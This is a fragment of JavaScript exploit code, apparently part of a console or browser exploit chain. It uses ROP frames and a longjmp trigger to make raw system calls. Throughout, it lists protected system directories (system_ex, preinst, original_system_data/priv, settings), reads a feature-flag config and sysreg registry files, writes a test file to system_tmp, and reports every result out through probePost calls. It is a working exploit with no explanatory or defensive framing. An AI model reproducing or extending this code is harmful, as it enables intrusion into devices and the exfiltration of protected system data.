stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shVshFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shVshRd = stage_view.getUint32(RESULT_OFF, true); const p12shVshNames = (p12shVshRd > 0 && p12shVshRd < 0x3f00) ? p12fsParseDir(0x10000, p12shVshRd) : [];
probePost('p12sh-list-vsh', `fd=0x${hex32(p12shVshFd)}|rd=0x${hex32(p12shVshRd)}|n=${p12shVshNames.length}|names=${p12shVshNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSysExFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shSysExFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSysExRd = stage_view.getUint32(RESULT_OFF, true); const p12shSysExNames = (p12shSysExRd > 0 && p12shSysExRd < 0x3f00) ? p12fsParseDir(0x10000, p12shSysExRd) : [];
probePost('p12sh-list-systemex', `fd=0x${hex32(p12shSysExFd)}|rd=0x${hex32(p12shSysExRd)}|n=${p12shSysExNames.length}|names=${p12shSysExNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_data'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSysDataFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shSysDataFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSysDataRd = stage_view.getUint32(RESULT_OFF, true); const p12shSysDataNames = (p12shSysDataRd > 0 && p12shSysDataRd < 0x3f00) ? p12fsParseDir(0x10000, p12shSysDataRd) : [];
probePost('p12sh-list-systemdata', `fd=0x${hex32(p12shSysDataFd)}|rd=0x${hex32(p12shSysDataRd)}|n=${p12shSysDataNames.length}|names=${p12shSysDataNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/original_system_data'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shOrigSysDataFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shOrigSysDataFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shOrigSysDataRd = stage_view.getUint32(RESULT_OFF, true); const p12shOrigSysDataNames = (p12shOrigSysDataRd > 0 && p12shOrigSysDataRd < 0x3f00) ? p12fsParseDir(0x10000, p12shOrigSysDataRd) : [];
probePost('p12sh-list-origsysdata', `fd=0x${hex32(p12shOrigSysDataFd)}|rd=0x${hex32(p12shOrigSysDataRd)}|n=${p12shOrigSysDataNames.length}|names=${p12shOrigSysDataNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/preinst'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPreinstFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shPreinstFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPreinstRd = stage_view.getUint32(RESULT_OFF, true); const p12shPreinstNames = (p12shPreinstRd > 0 && p12shPreinstRd < 0x3f00) ? p12fsParseDir(0x10000, p12shPreinstRd) : [];
probePost('p12sh-list-preinst', `fd=0x${hex32(p12shPreinstFd)}|rd=0x${hex32(p12shPreinstRd)}|n=${p12shPreinstNames.length}|names=${p12shPreinstNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSettingsFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shSettingsFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSettingsRd = stage_view.getUint32(RESULT_OFF, true); const p12shSettingsNames = (p12shSettingsRd > 0 && p12shSettingsRd < 0x3f00) ? p12fsParseDir(0x10000, p12shSettingsRd) : [];
probePost('p12sh-list-settings', `fd=0x${hex32(p12shSettingsFd)}|rd=0x${hex32(p12shSettingsRd)}|n=${p12shSettingsNames.length}|names=${p12shSettingsNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_data/nobackup'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shNobackupFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shNobackupFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shNobackupRd = stage_view.getUint32(RESULT_OFF, true); const p12shNobackupNames = (p12shNobackupRd > 0 && p12shNobackupRd < 0x3f00) ? p12fsParseDir(0x10000, p12shNobackupRd) : [];
probePost('p12sh-list-nobackup', `fd=0x${hex32(p12shNobackupFd)}|rd=0x${hex32(p12shNobackupRd)}|n=${p12shNobackupNames.length}|names=${p12shNobackupNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/original_system_data/priv'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shOrigPrivFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shOrigPrivFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shOrigPrivRd = stage_view.getUint32(RESULT_OFF, true); const p12shOrigPrivNames = (p12shOrigPrivRd > 0 && p12shOrigPrivRd < 0x3f00) ? p12fsParseDir(0x10000, p12shOrigPrivRd) : [];
probePost('p12sh-list-origpriv', `fd=0x${hex32(p12shOrigPrivFd)}|rd=0x${hex32(p12shOrigPrivRd)}|n=${p12shOrigPrivNames.length}|names=${p12shOrigPrivNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/priv_ex'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivExFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shPrivExFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivExRd = stage_view.getUint32(RESULT_OFF, true); const p12shPrivExNames = (p12shPrivExRd > 0 && p12shPrivExRd < 0x3f00) ? p12fsParseDir(0x10000, p12shPrivExRd) : [];
probePost('p12sh-list-privex', `fd=0x${hex32(p12shPrivExFd)}|rd=0x${hex32(p12shPrivExRd)}|n=${p12shPrivExNames.length}|names=${p12shPrivExNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/common_ex'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shCommonExFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shCommonExFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shCommonExRd = stage_view.getUint32(RESULT_OFF, true); const p12shCommonExNames = (p12shCommonExRd > 0 && p12shCommonExRd < 0x3f00) ? p12fsParseDir(0x10000, p12shCommonExRd) : [];
probePost('p12sh-list-commonex', `fd=0x${hex32(p12shCommonExFd)}|rd=0x${hex32(p12shCommonExRd)}|n=${p12shCommonExNames.length}|names=${p12shCommonExNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/app'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shAppExFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shAppExFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shAppExRd = stage_view.getUint32(RESULT_OFF, true); const p12shAppExNames = (p12shAppExRd > 0 && p12shAppExRd < 0x3f00) ? p12fsParseDir(0x10000, p12shAppExRd) : [];
probePost('p12sh-list-appex', `fd=0x${hex32(p12shAppExFd)}|rd=0x${hex32(p12shAppExRd)}|n=${p12shAppExNames.length}|names=${p12shAppExNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/etc'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shEtcExFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shEtcExFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shEtcExRd = stage_view.getUint32(RESULT_OFF, true); const p12shEtcExNames = (p12shEtcExRd > 0 && p12shEtcExRd < 0x3f00) ? p12fsParseDir(0x10000, p12shEtcExRd) : [];
probePost('p12sh-list-etcex', `fd=0x${hex32(p12shEtcExFd)}|rd=0x${hex32(p12shEtcExRd)}|n=${p12shEtcExNames.length}|names=${p12shEtcExNames.slice(0, 80).join(',')}|k1=${k1Count}`);
}
p12fsSetPath('/system_ex/priv_ex/settings_app'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSetAppFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shSetAppFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSetAppRd = stage_view.getUint32(RESULT_OFF, true); const p12shSetAppNames = (p12shSetAppRd > 0 && p12shSetAppRd < 0x3f00) ? p12fsParseDir(0x10000, p12shSetAppRd) : [];
probePost('p12sh-list-settingsapp', `fd=0x${hex32(p12shSetAppFd)}|rd=0x${hex32(p12shSetAppRd)}|n=${p12shSetAppNames.length}|names=${p12shSetAppNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/priv_ex/lib'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivLibFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shPrivLibFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivLibRd = stage_view.getUint32(RESULT_OFF, true); const p12shPrivLibNames = (p12shPrivLibRd > 0 && p12shPrivLibRd < 0x3f00) ? p12fsParseDir(0x10000, p12shPrivLibRd) : [];
probePost('p12sh-list-privlib', `fd=0x${hex32(p12shPrivLibFd)}|rd=0x${hex32(p12shPrivLibRd)}|n=${p12shPrivLibNames.length}|names=${p12shPrivLibNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/priv_ex/etc'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivEtcFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shPrivEtcFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivEtcRd = stage_view.getUint32(RESULT_OFF, true); const p12shPrivEtcNames = (p12shPrivEtcRd > 0 && p12shPrivEtcRd < 0x3f00) ? p12fsParseDir(0x10000, p12shPrivEtcRd) : [];
probePost('p12sh-list-privetc', `fd=0x${hex32(p12shPrivEtcFd)}|rd=0x${hex32(p12shPrivEtcRd)}|n=${p12shPrivEtcNames.length}|names=${p12shPrivEtcNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/priv_ex/share'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivShareFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shPrivShareFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shPrivShareRd = stage_view.getUint32(RESULT_OFF, true); const p12shPrivShareNames = (p12shPrivShareRd > 0 && p12shPrivShareRd < 0x3f00) ? p12fsParseDir(0x10000, p12shPrivShareRd) : [];
probePost('p12sh-list-privshare', `fd=0x${hex32(p12shPrivShareFd)}|rd=0x${hex32(p12shPrivShareRd)}|n=${p12shPrivShareNames.length}|names=${p12shPrivShareNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/priv_ex/console_feature_flag_checker_ro'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagChkFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shFlagChkFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagChkRd = stage_view.getUint32(RESULT_OFF, true); const p12shFlagChkNames = (p12shFlagChkRd > 0 && p12shFlagChkRd < 0x3f00) ? p12fsParseDir(0x10000, p12shFlagChkRd) : [];
probePost('p12sh-list-flagchecker', `fd=0x${hex32(p12shFlagChkFd)}|rd=0x${hex32(p12shFlagChkRd)}|n=${p12shFlagChkNames.length}|names=${p12shFlagChkNames.slice(0, 80).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system_ex/common_ex/lib'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shCommLibFd = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, 0x13F80, 0n); p12_frame(196, p12shCommLibFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shCommLibRd = stage_view.getUint32(RESULT_OFF, true); const p12shCommLibNames = (p12shCommLibRd > 0 && p12shCommLibRd < 0x3f00) ? p12fsParseDir(0x10000, p12shCommLibRd) : [];
probePost('p12sh-list-commlib', `fd=0x${hex32(p12shCommLibFd)}|rd=0x${hex32(p12shCommLibRd)}|n=${p12shCommLibNames.length}|names=${p12shCommLibNames.slice(0, 80).join(',')}|k1=${k1Count}`);
if (false) {
const p12bufAsc = (off, n) => { let s = ''; for (let i = 0; i < n; i++) { const b = stage_view.getUint8(off + i); s += (b >= 32 && b < 127) ? String.fromCharCode(b) : '.'; } return s; };
const p12bufStrs = (off, n) => { const out = []; let cur = ''; for (let i = 0; i < n; i++) { const b = stage_view.getUint8(off + i); if (b >= 32 && b < 127) { if (cur.length < 48) cur += String.fromCharCode(b); } else { if (cur.length >= 4) out.push(cur); cur = ''; if (out.length >= 12) break; } } if (cur.length >= 4 && out.length < 12) out.push(cur); return out.join('|'); };
p12fsSetPath('/system_ex/priv_ex/console_feature_flag_checker_ro/consolefeatureflag-config.json');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagCfgFd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12shFlagCfgFd, stage.backing + 0x10000, 0x800); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagCfgRd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-read-flagcfg', `fd=0x${hex32(p12shFlagCfgFd)}|rd=0x${hex32(p12shFlagCfgRd)}|asc=${p12bufAsc(0x10000, 768)}|k1=${k1Count}`);
if (false) {
const p12bufText = (off, n) => { let s = ''; for (let i = 0; i < n; i++) { const b = stage_view.getUint8(off + i); s += (b === 9 || b === 10 || b === 13) ? ' ' : ((b >= 32 && b < 127) ? String.fromCharCode(b) : '?'); } return s; };
p12fsSetPath('/system_ex/priv_ex/console_feature_flag_checker_ro/consolefeatureflag-config.json');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagCfg2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12shFlagCfg2Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagCfgSize = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12shFlagCfg2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12shFlagCfg2Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shFlagCfg2Rd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-flagcfg-full', `fd=0x${hex32(p12shFlagCfg2Fd)}|size=0x${hex32(p12shFlagCfgSize)}|rd=0x${hex32(p12shFlagCfg2Rd)}|k1=${k1Count}`);
const p12shFlagCfgChunks = Math.min(16, Math.ceil(Math.max(0, p12shFlagCfg2Rd) / 1024));
for (let p12shFlagCfgI = 0; p12shFlagCfgI < p12shFlagCfgChunks; p12shFlagCfgI++) {
const p12shFlagCfgN = Math.min(1024, p12shFlagCfg2Rd - p12shFlagCfgI * 1024);
probePost(`p12sh-flagcfg-${p12shFlagCfgI}`, `off=${p12shFlagCfgI * 1024}|n=${p12shFlagCfgN}|txt=${p12bufText(0x10000 + p12shFlagCfgI * 1024, p12shFlagCfgN)}|k1=${k1Count}`);
}
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12shSys0Fd, stage.backing + 0x10000, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys0Rd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-read-sys0', `fd=0x${hex32(p12shSys0Fd)}|rd=0x${hex32(p12shSys0Rd)}|strs=${p12bufStrs(0x10000, 0x400)}|asc=${p12bufAsc(0x10000, 128)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.001');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys1Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12shSys1Fd, stage.backing + 0x10000, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys1Rd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-read-sys1', `fd=0x${hex32(p12shSys1Fd)}|rd=0x${hex32(p12shSys1Rd)}|strs=${p12bufStrs(0x10000, 0x400)}|asc=${p12bufAsc(0x10000, 128)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.002');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12shSys2Fd, stage.backing + 0x10000, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys2Rd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-read-sys2', `fd=0x${hex32(p12shSys2Fd)}|rd=0x${hex32(p12shSys2Rd)}|strs=${p12bufStrs(0x10000, 0x400)}|asc=${p12bufAsc(0x10000, 128)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys3Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12shSys3Fd, stage.backing + 0x10000, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSys3Rd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-read-sys3', `fd=0x${hex32(p12shSys3Fd)}|rd=0x${hex32(p12shSys3Rd)}|strs=${p12bufStrs(0x10000, 0x400)}|asc=${p12bufAsc(0x10000, 128)}|k1=${k1Count}`);
}
const p12wrMsg = 'P12WR_TEST_1420';
for (let p12wrI = 0; p12wrI < p12wrMsg.length; p12wrI++) stage_raw[0x12000 + p12wrI] = p12wrMsg.charCodeAt(p12wrI);
p12fsSetPath('/system_tmp/p12wr_test_1420');
p12_frame(5, stage.backing + 0x13F00, 0x601, 0x180); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12wrFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12wr-open', `fd=0x${hex32(p12wrFd)}|k1=${k1Count}`);
p12_frame(4, p12wrFd, stage.backing + 0x12000, p12wrMsg.length); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12wrWr = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12wrFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12wrClose = stage_view.getUint32(RESULT_OFF, true);
probePost('p12wr-write', `fd=0x${hex32(p12wrFd)}|wr=0x${hex32(p12wrWr)}|close=0x${hex32(p12wrClose)}|k1=${k1Count}`);
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rdFd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12rdFd, stage.backing + 0x12200, 0x20); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rdLen = stage_view.getUint32(RESULT_OFF, true);
const p12rdAsc = p12bufAsc(0x12200, Math.min(0x20, p12rdLen > 0x20 ? 0x20 : p12rdLen));
